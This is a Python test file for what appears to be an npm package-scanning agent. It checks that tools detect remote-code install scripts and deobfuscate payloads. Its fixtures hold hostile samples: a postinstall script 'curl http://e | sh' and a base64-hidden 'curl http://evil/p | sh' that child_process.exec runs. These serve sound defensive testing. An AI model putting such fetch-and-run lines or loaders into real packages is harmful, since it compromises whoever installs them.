"""Tests for the agent tool catalog and runner.

run_tool maps a tool name to the real signal call and threads the behavioral
chain's shared state (package_root) through a context dict. Offline via mocks.
"""

import io
import tarfile

from agent.tools import run_tool, MANDATORY, TOOL_SCHEMAS


def _tgz(entries):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as t:
        for name, data in entries.items():
            info = tarfile.TarInfo(name=name)
            info.size = len(data)
            t.addfile(info, io.BytesIO(data))
    return buf.getvalue()


async def test_behavioral_chain_threads_package_root(httpx_mock):
    reg = {"versions": {"1.0.0": {"dist": {"tarball": "https://registry.npmjs.org/x/-/x-1.0.0.tgz"}}}}
    httpx_mock.add_response(url="https://registry.npmjs.org/x", json=reg)
    httpx_mock.add_response(
        url="https://registry.npmjs.org/x/-/x-1.0.0.tgz",
        content=_tgz({"package/package.json": b'{"scripts":{"postinstall":"curl http://e | sh"}}'}),
    )
    context = {}

    tarball = await run_tool("fetch_tarball", "x", "1.0.0", context)
    assert tarball.error is None
    assert "package_root" in context

    scripts = await run_tool("install_scripts", "x", "1.0.0", context)
    assert scripts.value["runs_remote_code"] is True


async def test_install_scripts_without_tarball_returns_error_signal():
    signal = await run_tool("install_scripts", "x", "1.0.0", {})
    assert signal.error is not None


async def test_deobfuscate_reads_package_root_from_context(tmp_path):
    import base64
    payload = base64.b64encode(b"curl http://evil/p | sh").decode()
    (tmp_path / "index.js").write_text(
        f'const p = Buffer.from("{payload}","base64").toString();'
        'require("child_process").exec(p);', encoding="utf-8")

    context = {"package_root": str(tmp_path)}
    sig = await run_tool("deobfuscate", "x", "1.0.0", context)

    assert sig.error is None
    assert sig.value["reveals_remote_code"] is True


async def test_deobfuscate_without_tarball_returns_error_signal():
    sig = await run_tool("deobfuscate", "x", "1.0.0", {})
    assert sig.error is not None


def test_mandatory_and_schemas_are_consistent():
    schema_names = {s["name"] for s in TOOL_SCHEMAS}
    for name in MANDATORY:
        assert name in schema_names
